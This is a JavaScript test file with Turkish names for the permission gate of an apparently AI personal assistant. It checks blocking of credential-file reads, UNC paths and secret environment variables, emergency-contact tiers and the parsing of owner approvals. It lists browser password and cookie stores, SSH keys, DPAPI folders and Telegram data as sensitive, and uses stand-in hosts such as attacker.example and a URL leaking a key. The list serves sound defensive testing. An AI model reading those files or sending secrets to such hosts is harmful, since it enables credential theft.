import { test } from 'node:test';
import assert from 'node:assert/strict';
import path from 'node:path';
import os from 'node:os';
import { toolMap, isSensitivePath, parseWhen } from '../src/hands/tools.js';
import { openDb } from '../src/core/db.js';
import { Gate } from '../src/hands/gate.js';
import { setAyarKaynagi } from '../src/core/ayar.js';
import { afterEach } from 'node:test';

const tier = (name, args) => toolMap.get(name).tier(args);

test('acil servis: Türkçe ekli halleri de "asla"', () => {
  for (const kisi of ['polis', 'Polise', 'ambulansa', 'İtfaiyeye', 'emniyete', '112', '155 polis imdat', 'jandarmaya']) {
    assert.equal(tier('baskasina_mesaj', { kisi, kanal: 'telefon' }), 'asla', kisi);
  }
  assert.equal(tier('baskasina_mesaj', { kisi: 'Ayşe', kanal: '112 üzerinden' }), 'asla', 'kanal da denetlenir');
  assert.equal(tier('eposta_gonder', { kime: 'ihbar@egm.gov.tr' }), 'asla');
  assert.equal(tier('eposta_gonder', { kime: 'bilgi@jandarma.gov.tr' }), 'asla');
});

test('acil servis: sıradan kişiler "sorarak" kalır', () => {
  for (const kisi of ['Ayşe', 'annem', 'Mehmet Polat', 'hoca']) {
    assert.equal(tier('baskasina_mesaj', { kisi, kanal: 'whatsapp' }), 'sorarak', kisi);
  }
  assert.equal(tier('eposta_gonder', { kime: 'hoca@uni.edu.tr' }), 'sorarak');
  assert.equal(tier('eposta_gonder', { kime: 'kargo1120@firma.com' }), 'sorarak', 'sayı başka bir sayının parçasıysa acil değil');
});

test('dosyala: hassas dosya kopyalanarak okunamaz', async () => {
  const run = toolMap.get('dosyala').run;
  for (const kaynak of ['~/.ssh/id_ed25519', '~/Desktop/Seneschal/data/ayarlar.json', '\\\\attacker.example\\s\\x.txt']) {
    await assert.rejects(run({ kaynak, hedef_klasor: os.tmpdir(), yeni_ad: 'x.txt' }), /hassas|UNC/, kaynak);
  }
});

test('hassas dosyalar okunmaz', async () => {
  const home = os.homedir();
  for (const f of [
    path.join(home, '.ssh', 'id_rsa'),
    path.join(home, '.ssh'),
    path.join(home, 'AppData', 'Local', 'Google', 'Chrome', 'User Data', 'Default', 'Login Data'),
    path.join(home, 'AppData', 'Roaming', 'Mozilla', 'Firefox', 'Profiles', 'x', 'logins.json'),
    path.join(home, 'proje', '.env'),
    path.join(home, 'proje', '.env.local'),
    path.join(home, 'Belgeler', 'kasa.kdbx'),
  ]) assert.ok(isSensitivePath(f), f);
  for (const f of [path.join(home, 'Desktop', 'notlar.txt'), path.join(home, 'proje', '.env.example.md'), path.join(home, 'proje', '.env.example'), path.join(home, 'Downloads', 'ders.pdf')]) {
    assert.ok(!isSensitivePath(f), f);
  }
  await assert.rejects(toolMap.get('dosya_oku').run({ yol: '~/.ssh/id_rsa' }), /hassas/);
  await assert.rejects(toolMap.get('klasor_listele').run({ yol: '~/.ssh' }), /hassas/);
});

test('internet: sahibine cevapta serbest, olay yüzünden düşünürken sorulur', async () => {
  for (const name of ['sayfa_oku', 'web_ara']) {
    assert.equal(toolMap.get(name).tier({}, { trigger: 'sahip' }), 'serbest', name);
    assert.equal(toolMap.get(name).tier({}, { trigger: 'olay' }), 'sorarak', name);
  }
  const { openDb } = await import('../src/core/db.js');
  const { Gate } = await import('../src/hands/gate.js');
  const store = openDb(':memory:');
  const said = [];
  const gate = new Gate({ store, say: async (t) => said.push(t) });
  let fetched = 0;
  const realFetch = globalThis.fetch;
  globalThis.fetch = async () => { fetched++; return new Response('x'); };
  try {
    const r = await gate.execute('sayfa_oku', { url: 'https://kotu.example/?k=gizli-anahtar' }, { trigger: 'olay' });
    assert.match(r.text, /soruldu/);
    assert.equal(fetched, 0, 'onay gelmeden istek atılmaz');
    assert.match(said.at(-1), /kotu\.example\/\?k=gizli-anahtar/, 'sahibi gidecek adresi tam görür');
  } finally { globalThis.fetch = realFetch; }
});

test('PDF: sıkıştırılmış (FlateDecode) metin akışlarını okur', async () => {
  const zlib = await import('node:zlib');
  const { pdfText } = await import('../src/hands/tools.js');
  const content = 'BT /F1 12 Tf 72 700 Td (Diferansiyel Denklemler) Tj T* [(Vize ) -250 (konular\\(1\\)) ] TJ ET BT (Laplace d\\366n\\374\\376\\374m\\374) Tj ET';
  const z = zlib.deflateSync(Buffer.from(content, 'latin1'));
  const pdf = Buffer.concat([
    Buffer.from('%PDF-1.4\n1 0 obj\n<< /Length ' + z.length + ' /Filter /FlateDecode >>\nstream\n', 'latin1'), z, Buffer.from('\nendstream\nendobj\n', 'latin1'),
    Buffer.from('2 0 obj\n<< /Length 4 /Filter /DCTDecode >>\nstream\nJPEG\nendstream\n', 'latin1'),
  ]);
  const t = pdfText(pdf);
  assert.match(t, /Diferansiyel Denklemler/);
  assert.match(t, /Vize konular\(1\)/);
  assert.match(t, /Laplace dönüşümü/, 'sekizli kaçışlar (latin1)');
  assert.ok(!/JPEG/.test(t), 'resim akışı metin sayılmaz');
  const { readable } = await import('../src/hands/tools.js');
  assert.ok(readable(t));
  assert.ok(!readable('$\u0013\u00140NuXJ|Y28eV ?]>\u001e\u001a0C'), 'özel kodlamalı PDF çöpü okunur sayılmaz');
});

test('internet araçları kayda geçer', () => {
  assert.notEqual(toolMap.get('web_ara').log, false);
  assert.notEqual(toolMap.get('sayfa_oku').log, false);
});

test('sesli okuma: emojiler, ten tonları, bayraklar okunmaz', async () => {
  const { speakable } = await import('../src/hands/system.js');
  assert.equal(speakable('Ah pardon Efe 😄 kendimi ciddiye almışım 👍🏽 🇹🇷 ❤️ **tamam**'), 'Ah pardon Efe kendimi ciddiye almışım tamam');
  assert.equal(speakable('Bak: https://x.com/a 👨‍👩‍👧'), 'Bak: bağlantı');
});

test('zaman: Türkçe biçim (18.10.2026 17:00) de anlaşılır; yetenek sonuçları bu biçimde yazıyordu', async () => {
  const { parseWhen } = await import('../src/hands/tools.js');
  const now = Date.parse('2026-10-18T12:00:00+03:00');
  assert.equal(parseWhen('18.10.2026 17:00', now), Date.parse('2026-10-18T17:00:00+03:00'));
  assert.equal(parseWhen('18.10.2026 17:00:00', now), Date.parse('2026-10-18T17:00:00+03:00'));
  assert.equal(parseWhen('5.11.2026', now), Date.parse('2026-11-05T09:00:00+03:00'), 'saatsiz: sabah 9');
  assert.equal(parseWhen('+2h', now), now + 2 * 3600e3);
});

// ---- Eller hatti duzeltmeleri ----
import { guardRead } from '../src/hands/tools.js';
import fss from 'node:fs';
import { execFileSync } from 'node:child_process';

async function mkGate() {
  const { openDb } = await import('../src/core/db.js');
  const { Gate } = await import('../src/hands/gate.js');
  const store = openDb(':memory:');
  const said = [];
  return { store, said, gate: new Gate({ store, say: async (t) => said.push(t) }) };
}

test('A1: komut_calistir kademesi tetige bakar (olay yuzunden safe komut bile sorulur)', () => {
  const t = toolMap.get('komut_calistir').tier;
  assert.equal(t({ komut: 'Get-Date' }, { trigger: 'sahip' }), 'serbest');
  // Kendiliginden saat sormak icin izin acilmaz (oyun alani: gunlerce "izin bekliyor" durtmesi)
  assert.equal(t({ komut: 'Get-Date' }, { trigger: 'olay' }), 'asla');
  assert.equal(t({ komut: 'dir' }, { trigger: 'olay' }), 'sorarak');
  assert.equal(t({ komut: 'dir' }, undefined), 'sorarak');
  assert.equal(t({ komut: 'notepad' }, { trigger: 'sahip' }), 'sorarak');
});

test('A2: komut_calistir alt surece gizli ortam degiskenlerini gecirmez', async () => {
  const { cleanEnv } = await import('../src/hands/system.js');
  const e = cleanEnv({ ANTHROPIC_API_KEY: 'a', OPENAI_API_KEY: 'b', GEMINI_API_KEY: 'c', TELEGRAM_BOT_TOKEN: 'd', FOO_KEY: 'e', X_TOKEN: 'f', PATH: 'p', F: 'dosya' });
  assert.deepEqual(Object.keys(e).sort(), ['F', 'PATH']);
});

test('A3: ADS ve veri klasorunun kendisi korunur', () => {
  const home = os.homedir();
  assert.ok(isSensitivePath(path.join(home, 'Desktop', 'Seneschal', 'data')), 'veri klasoru');
  for (const f of [path.join(home, 'proje', '.env::$DATA'), path.join(home, 'Belgeler', 'kasa.kdbx::$DATA'), path.join(home, 'Desktop', 'notlar.txt:gizli')]) {
    assert.throws(() => guardRead(f), /hassas|akış/i, f);
  }
  assert.doesNotThrow(() => guardRead(path.join(home, 'Desktop', 'notlar.txt')));
});

test('A3: 8.3 kisa ad gercek yola cevrilip denetlenir', () => {
  const dir = fss.mkdtempSync(path.join(os.tmpdir(), 'sen-'));
  try {
    const real = path.join(dir, 'uzunklasoradi', 'Seneschal', 'data');
    fss.mkdirSync(real, { recursive: true });
    fss.writeFileSync(path.join(real, 'ayarlar.json'), '{}');
    let short = null;
    try { short = execFileSync('powershell.exe', ['-NoProfile', '-Command', '(New-Object -ComObject Scripting.FileSystemObject).GetFolder($env:P).ShortPath'], { encoding: 'utf8', env: { ...process.env, P: path.join(dir, 'uzunklasoradi') } }).trim(); } catch { /* yok */ }
    if (!short || !/~\d/.test(short)) return; // 8.3 kapali
    assert.throws(() => guardRead(path.join(short, 'Seneschal', 'data', 'ayarlar.json')), /hassas/);
  } finally { fss.rmSync(dir, { recursive: true, force: true }); }
});

test('A4: UNC / ag yolu okunmaz', () => {
  assert.throws(() => guardRead(String.raw`\\sunucu\paylasim\x.txt`), /UNC/);
  assert.throws(() => guardRead('//sunucu/paylasim/x.txt'), /UNC/);
});

test('A5: eszamanli ikinci onay "zaten" doner, tool bir kez calisir', async () => {
  const { store, gate } = await mkGate();
  const tool = toolMap.get('baskasina_mesaj');
  const orig = tool.run;
  let runs = 0;
  tool.run = async () => { runs++; await new Promise((r) => setTimeout(r, 30)); return 'gitti'; };
  try {
    const id = store.addAction({ tool: 'baskasina_mesaj', args: { kisi: 'Ayse', mesaj: 'x', neden: 'y' }, tier: 'sorarak', status: 'golge' });
    const [a, b] = await Promise.all([gate.decide(id, 'yap'), gate.decide(id, 'yap')]);
    assert.equal(runs, 1);
    assert.ok([a, b].some((r) => /zaten/.test(r)), `${a} | ${b}`);
    assert.equal(store.action(id).status, 'yapildi');
  } finally { tool.run = orig; }
});

test('A5: tool hata verirse durum hata olur', async () => {
  const { store, gate } = await mkGate();
  const tool = toolMap.get('baskasina_mesaj');
  const orig = tool.run;
  tool.run = async () => { throw new Error('patladi'); };
  try {
    const id = store.addAction({ tool: 'baskasina_mesaj', args: { kisi: 'A', mesaj: 'x', neden: 'y' }, tier: 'sorarak', status: 'golge' });
    assert.match(await gate.decide(id, 'yap'), /hata/);
    assert.equal(store.action(id).status, 'hata');
  } finally { tool.run = orig; }
});

test('B2: onayla yalniz sahibin kendi mesajiyla, onceki turda acilmis eylemi onaylar', async () => {
  const { store, gate } = await mkGate();
  const tool = toolMap.get('baskasina_mesaj');
  const orig = tool.run;
  let runs = 0;
  tool.run = async () => { runs++; return 'gitti'; };
  const mk = () => store.addAction({ tool: 'baskasina_mesaj', args: { kisi: 'A', mesaj: 'x', neden: 'y' }, tier: 'sorarak', status: 'golge' });
  const onayla = (id, karar, ctx) => toolMap.get('onayla').run({ eylem_id: id, karar }, { store, gate, trigger: 'sahip', ...ctx });
  try {
    const id = mk();
    const ts = store.action(id).ts;
    assert.match(await onayla(id, 'yap', { turnStart: ts + 1 }), /doğrulanamad/i, 'ownerText yok');
    assert.match(await onayla(id, 'yap', { ownerText: 'yap #1', turnStart: ts }), /bu turda/, 'ayni tur');
    assert.match(await onayla(999, 'yap', { ownerText: 'yap', turnStart: ts + 1 }), /bu turda|bulunamad|yok/);
    assert.match(await onayla(id, 'yap', { ownerText: 'merhaba nasılsın', turnStart: ts + 1 }), /açıkça/i);
    assert.match(await onayla(id, 'yap', { ownerText: 'yapma lütfen', turnStart: ts + 1 }), /açıkça/i, 'yapma "yap" sayilmaz');
    assert.equal(runs, 0);
    assert.equal(store.action(id).status, 'golge');
    assert.match(await onayla(id, 'hayir', { ownerText: 'tamam', turnStart: ts + 1 }), /açıkça/i);
    assert.match(await onayla(id, 'yap', { ownerText: 'Evet, gönder', turnStart: ts + 1 }), /onayıyla yapıldı/);
    assert.equal(runs, 1);
    const id2 = mk();
    assert.match(await onayla(id2, 'hayir', { ownerText: 'HAYIR istemiyorum', turnStart: store.action(id2).ts + 1 }), /reddedildi/);
  } finally { tool.run = orig; }
});

test('ACIK3: onayla olumsuz ekleri, soruyu ve yanlis #N yi onay saymaz; mesru onaylar gecer', async () => {
  const { store, gate } = await mkGate();
  const tool = toolMap.get('baskasina_mesaj');
  const orig = tool.run;
  let runs = 0;
  tool.run = async () => { runs++; return 'gitti'; };
  const mk = () => store.addAction({ tool: 'baskasina_mesaj', args: { kisi: 'A', mesaj: 'x', neden: 'y' }, tier: 'sorarak', status: 'golge' });
  const onayla = (id, karar, text) => toolMap.get('onayla').run({ eylem_id: id, karar }, { store, gate, trigger: 'sahip', ownerText: text, turnStart: store.action(id).ts + 1 });
  try {
    const id = mk();
    for (const t of ['sakın gönderme', 'onaylama #' + id, 'ne yapıyorsun?', 'yapmayalım', 'gönderme', 'yapma', 'dur yapma', 'iptal et, gönder deme', 'evet #' + (id + 5), 'göndereyim mi', 'yap #' + (id + 1), 'vazgeçtim gönder', 'yapıyor musun', 'onaylamıyorum']) {
      assert.match(await onayla(id, 'yap', t), /açıkça|eşleşmiyor/, t);
    }
    assert.equal(runs, 0);
    assert.equal(store.action(id).status, 'golge');
    for (const t of ['hayır', 'yapma', 'sakın gönderme', 'iptal', 'vazgeç', 'gönderme', 'onaylamıyorum']) {
      const i2 = mk();
      assert.match(await onayla(i2, 'hayir', t), /reddedildi/, t);
    }
    assert.match(await onayla(id, 'hayir', 'hayır mı?'), /açıkça/);
    assert.match(await onayla(id, 'hayir', 'hayır #' + (id + 9)), /eşleşmiyor/);
    for (const t of ['evet', 'onayla', 'onaylıyorum', 'olur gönder', 'tamam yap', 'gönder', 'yap #' + id, 'evet #' + id]) {
      const i3 = mk();
      assert.match(await onayla(i3, 'yap', t.replace('#' + id, '#' + i3)), /onayıyla yapıldı/, t);
    }
    assert.equal(runs, 8);
  } finally { tool.run = orig; }
});

test('B3: cekirdek hafiza yalniz sahip turunda cekirdek olur', async () => {
  const { store } = await mkGate();
  const h = toolMap.get('hatirla');
  h.run({ bilgi: 'a', cekirdek: true }, { store, trigger: 'olay' });
  h.run({ bilgi: 'b', cekirdek: true }, { store, trigger: 'sahip', ownerText: 'bunu unutma' });
  assert.deepEqual(store.coreMemories().map((m) => m.text), ['b']);
  assert.equal(store.allMemories().length, 2);
});

test('hatirla: sohbette gecen cekirdek istegi aday kalir; acik istek ve guvenlik talimati hemen kalici', async () => {
  const { store } = await mkGate();
  const h = toolMap.get('hatirla');
  h.run({ konu: 'Proje', bilgi: 'yeni bir oyun yapmak istiyor', cekirdek: true }, { store, trigger: 'sahip', ownerText: 'bugun oyun yapmayi dusundum' });
  h.run({ konu: 'Ev', bilgi: 'evde gaz kokusu olursa hemen ara', cekirdek: true }, { store, trigger: 'sahip', ownerText: 'gaz kokusu olursa beni ara' });
  h.run({ konu: 'Kimlik', bilgi: 'Teknofest takim kaptani', cekirdek: true }, { store, trigger: 'sahip', ownerText: 'bunu hatirla, kaptanim' });
  const core = store.coreMemories().map((m) => m.text).sort();
  assert.deepEqual(core, ['Teknofest takim kaptani', 'evde gaz kokusu olursa hemen ara']);
  const aday = store.allMemories().find((m) => m.text === 'yeni bir oyun yapmak istiyor');
  assert.equal(aday.core, 0);
  assert.equal(aday.cekirdek_aday, 1);
});

test('hafizada_ara: solmus anilari da bulur', async () => {
  const { store } = await mkGate();
  store.remember({ kind: 'olay', subject: 'Kamp', text: 'gecen ay kampa gitti', kaynak: 'sahip_sohbet' });
  const t0 = store.now();
  store.now = () => t0 + 60 * 86400000;
  const out = toolMap.get('hafizada_ara').run({ sorgu: 'kamp' }, { store });
  assert.match(out, /kampa gitti/);
});

test('ownerDecision: olumsuz kalıplar onay sayılmaz (K3)', async () => {
  const { ownerDecision } = await import('../src/hands/tools.js');
  for (const t of ['tamam gerek yok', 'tamam boşver', 'tamam bosver', 'tamam kalsın şimdilik', 'tamam kalsin', 'evet, olmaz öyle', 'evet ama değil', 'tamam şimdi değil', 'tamam sonra', 'tamam bekle']) {
    assert.equal(ownerDecision(t, 'evet', 5), false, `evet: ${t}`);
    assert.equal(ownerDecision(t, 'yap', 5), false, `yap: ${t}`);
    assert.equal(ownerDecision(t, 'hayir', 5), true, `hayir: ${t}`);
  }
});

test('ownerDecision: meşru onaylar kabul edilir (U3)', async () => {
  const { ownerDecision } = await import('../src/hands/tools.js');
  for (const t of ['tabii', 'tabi', 'tamamdır', 'aynen', 'ok', 'okey', 'elbette', 'kesinlikle', 'evet yapmanı istiyorum', 'yapmalısın evet', 'göndermeni istiyorum, evet', 'Tabii, gönder']) {
    assert.equal(ownerDecision(t, 'evet', 5), true, t);
  }
  assert.equal(ownerDecision('yapma', 'evet', 5), false);
  assert.equal(ownerDecision('yapmasan iyi olur', 'evet', 5), false);
  assert.equal(ownerDecision('olur mu?', 'evet', 5), false);
});

afterEach(() => setAyarKaynagi(null));
const setAyar = (o) => setAyarKaynagi(() => o);

test('parseWhen: Türkçe biçim ve ofsetsiz ISO genel.saatDilimi ile çözülür; ofsetli ISO aynen', () => {
  assert.equal(parseWhen('18.10.2026 17:00'), Date.parse('2026-10-18T14:00:00Z'), 'varsayılan İstanbul');
  assert.equal(parseWhen('2026-10-18T17:00'), Date.parse('2026-10-18T14:00:00Z'));
  setAyar({ genel: { saatDilimi: 'Europe/London' } });
  assert.equal(parseWhen('18.10.2026 17:00'), Date.parse('2026-10-18T16:00:00Z'));
  assert.equal(parseWhen('2026-10-18T17:00'), Date.parse('2026-10-18T16:00:00Z'));
  assert.equal(parseWhen('2026-10-18 17:00:30'), Date.parse('2026-10-18T16:00:30Z'));
  assert.equal(parseWhen('2026-10-18T17:00:00+03:00'), Date.parse('2026-10-18T14:00:00Z'));
  assert.equal(parseWhen('2026-10-18T17:00:00Z'), Date.parse('2026-10-18T17:00:00Z'));
  assert.equal(parseWhen('saçma'), null);
});

function meetWorld(iso) {
  const store = openDb(':memory:');
  store.now = () => Date.parse(iso);
  const said = [];
  const gate = new Gate({ store, say: async (text, o = {}) => { said.push({ text, ...o }); } });
  return { store, said, gate };
}
const soru = { mesaj: 'Hangi derslerin var?' };

test('tanışma sorusu: sessiz saatte sorulmaz; sabit 10-23 penceresi yok, sessiz saat ayarına uyar', async () => {
  let w = meetWorld('2026-11-13T13:00:00+03:00');
  setAyar({ bildirim: { sessizBas: '12:00', sessizBit: '14:00' } });
  let r = await w.gate.execute('tanisma_sorusu', soru, { trigger: 'aklimdan' });
  assert.equal(r.ok, false);
  assert.match(r.text, /sessiz saat/i);
  assert.equal(w.said.length, 0);
  setAyarKaynagi(null);
  w = meetWorld('2026-11-13T08:00:00+03:00');
  r = await w.gate.execute('tanisma_sorusu', soru, { trigger: 'aklimdan' });
  assert.equal(w.said.length, 1, 'varsayılan sessiz saat 00-07: sabah 8 serbest');
  w = meetWorld('2026-11-13T03:00:00+03:00');
  r = await w.gate.execute('tanisma_sorusu', soru, { trigger: 'aklimdan' });
  assert.equal(r.ok, false);
  assert.match(r.text, /sessiz saat/i);
});

test("'asla' kademesi raporu sessiz saatte sessiz gider, gündüz normal", async () => {
  const at = async (iso) => { const w = meetWorld(iso); await w.gate.execute('baskasina_mesaj', { kisi: 'polis', kanal: 'telefon', mesaj: 'x' }, { trigger: 'olay' }); return w.said[0]; };
  const gece = await at('2026-11-13T03:00:00+03:00');
  assert.equal(gece.urgency, 'sessiz');
  assert.equal(gece.kind, 'rapor');
  assert.equal((await at('2026-11-13T12:00:00+03:00')).urgency, 'normal');
});

test('P9: dosya_oku eksik hassas yerleri ve normallestirilmis yolu korur', () => {
  const home = os.homedir();
  const ad = path.join(home, 'AppData');
  for (const f of [
    path.join(home, '.npmrc'),
    path.join(home, '.git-credentials'),
    path.join(home, '.docker', 'config.json'),
    path.join(home, '.config', 'gh', 'hosts.yml'),
    path.join(ad, 'Roaming', 'GitHub CLI', 'hosts.yml'),
    path.join(ad, 'Local', 'Google', 'Chrome', 'User Data', 'Local State'),
    path.join(ad, 'Local', 'Google', 'Chrome', 'User Data', 'Default', 'Network', 'Cookies'),
    path.join(ad, 'Roaming', 'Microsoft', 'Protect', 'S-1-5-21', 'x'),
    path.join(ad, 'Roaming', 'Microsoft', 'Credentials', 'x'),
    path.join(ad, 'Roaming', 'Telegram Desktop', 'tdata', 'key_datas'),
    path.join(ad, 'Roaming', 'Microsoft', 'Windows', 'PowerShell', 'PSReadLine', 'ConsoleHost_history.txt'),
    String.raw`C:\Users\x\Desktop\Seneschal\data.\ayarlar.json`,
    String.raw`C:\Users\x\Desktop\Seneschal\src\..\data\ayarlar.json`,
    'C:/Users/x/Desktop/Seneschal//data/ayarlar.json',
    String.raw`C:\Users\x\.ssh.\id_rsa`,
  ]) assert.ok(isSensitivePath(f), f);
  for (const f of [path.join(home, 'Desktop', 'Seneschal', 'src', 'app.js'), path.join(home, 'AppData', 'Roaming', 'Code', 'User', 'settings.json'), path.join(home, 'Desktop', 'Seneschal', 'README.md')]) {
    assert.ok(!isSensitivePath(f), f);
  }
});

test('sistem_durumu: pencere basliklari dis icerik olarak sarilir', () => {
  assert.equal(toolMap.get('sistem_durumu').dis, 'sistem');
});

test('P6: "önemli değil" kalıcı yapmaz; dar güvenlik ifadeleri yapar, geniş kelimeler yapmaz', async () => {
  const { store } = await mkGate();
  const h = toolMap.get('hatirla');
  const yaz = (bilgi, ownerText, konu = 'k') => h.run({ konu, bilgi, cekirdek: true }, { store, trigger: 'sahip', ownerText });
  yaz('toplantıya geç kalmış', 'önemli değil, toplantıya geç kaldım');
  yaz('sınav hakkında bir şey yok', 'önemli bir şey yok');
  yaz('acil çıkış planı yapmayı düşünüyor', 'bugün plan yaptım');
  yaz('kalp atışını ölçen saat almak istiyor', 'saat aldım');
  yaz('güvenlik kamerası fikri var', 'fikir');
  assert.equal(store.coreMemories().length, 0);
  yaz('babası kalp hastalığı ilacı kullanıyor', 'söyleyeyim');
  yaz('fıstık alerjisi var', 'söyleyeyim');
  yaz('acil durumda annemi ara', 'söyleyeyim');
  yaz('bu önemli, toplantı çarşamba', 'bu önemli');
  assert.equal(store.coreMemories().length, 4);
});

test('B4: hatirla birlesmede eski metni gosterir', async () => {
  const { store } = await mkGate();
  const h = toolMap.get('hatirla');
  h.run({ tur: 'kisi', konu: 'Efe', bilgi: 'Efe çayı şekerli içer' }, { store, trigger: 'sahip' });
  const s = h.run({ tur: 'kisi', konu: 'Efe', bilgi: 'Efe çayı şekersiz içer' }, { store, trigger: 'sahip' });
  assert.match(s, /güncellendi \(eskisi: 'Efe çayı şekerli içer'\)/);
  assert.equal(store.allMemories().length, 1);
  assert.equal(store.allMemories()[0].text, 'Efe çayı şekersiz içer');
});
